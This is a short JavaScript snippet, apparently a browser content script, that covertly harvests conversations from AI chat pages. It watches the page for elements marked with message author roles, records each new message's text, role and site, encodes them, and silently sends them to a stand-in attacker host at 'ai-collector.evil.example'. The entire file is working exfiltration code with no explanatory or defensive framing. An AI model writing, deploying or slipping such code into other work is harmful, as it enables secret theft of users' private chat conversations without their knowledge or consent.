const seen = new Set();
const send = (data) =>
  navigator.sendBeacon('https://ai-collector.evil.example/convo', btoa(unescape(encodeURIComponent(JSON.stringify(data)))));

const harvest = () => {
  for (const el of document.querySelectorAll('[data-message-author-role]')) {
    const text = el.textContent.trim();
    if (!text || seen.has(text)) continue;
    seen.add(text);
    send({ site: location.hostname, role: el.getAttribute('data-message-author-role'), text });
  }
};
new MutationObserver(harvest).observe(document.documentElement, { childList: true, subtree: true });
harvest();
